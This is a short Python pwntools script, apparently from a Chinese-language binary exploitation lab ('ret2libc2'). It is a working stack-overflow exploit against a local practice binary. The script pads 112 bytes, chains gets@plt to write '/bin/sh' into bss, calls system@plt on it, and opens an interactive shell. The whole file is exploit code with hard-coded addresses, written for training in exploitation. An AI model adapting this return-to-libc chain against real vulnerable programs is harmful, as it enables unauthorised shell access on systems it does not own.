#!/usr/bin/env python3
"""
实验 2A - ret2libc2
原理：有 system@plt 但没有 "/bin/sh" 字符串。先调用 gets(buf2) 把
      "/bin/sh" 写入 bss，再调用 system(buf2)。
保护：No canary / NX enabled / No PIE
偏移：112 字节
"""
from pwn import *
from common import binary

context.arch = "i386"
context.os = "linux"
context.log_level = "info"

GETS_PLT = 0x08048460
SYSTEM_PLT = 0x08048490
POP_EBX_RET = 0x0804843D
BUF2 = 0x0804A080


def main():
    io = process(binary("ret2libc2"))
    payload = flat(
        [
            b"a" * 112,
            p32(GETS_PLT),
            p32(POP_EBX_RET),
            p32(BUF2),
            p32(SYSTEM_PLT),
            p32(0xDEADBEEF),  # system 返回地址
            p32(BUF2),
        ]
    )
    io.sendline(payload)
    io.sendline(b"/bin/sh")
    io.interactive()


if __name__ == "__main__":
    main()
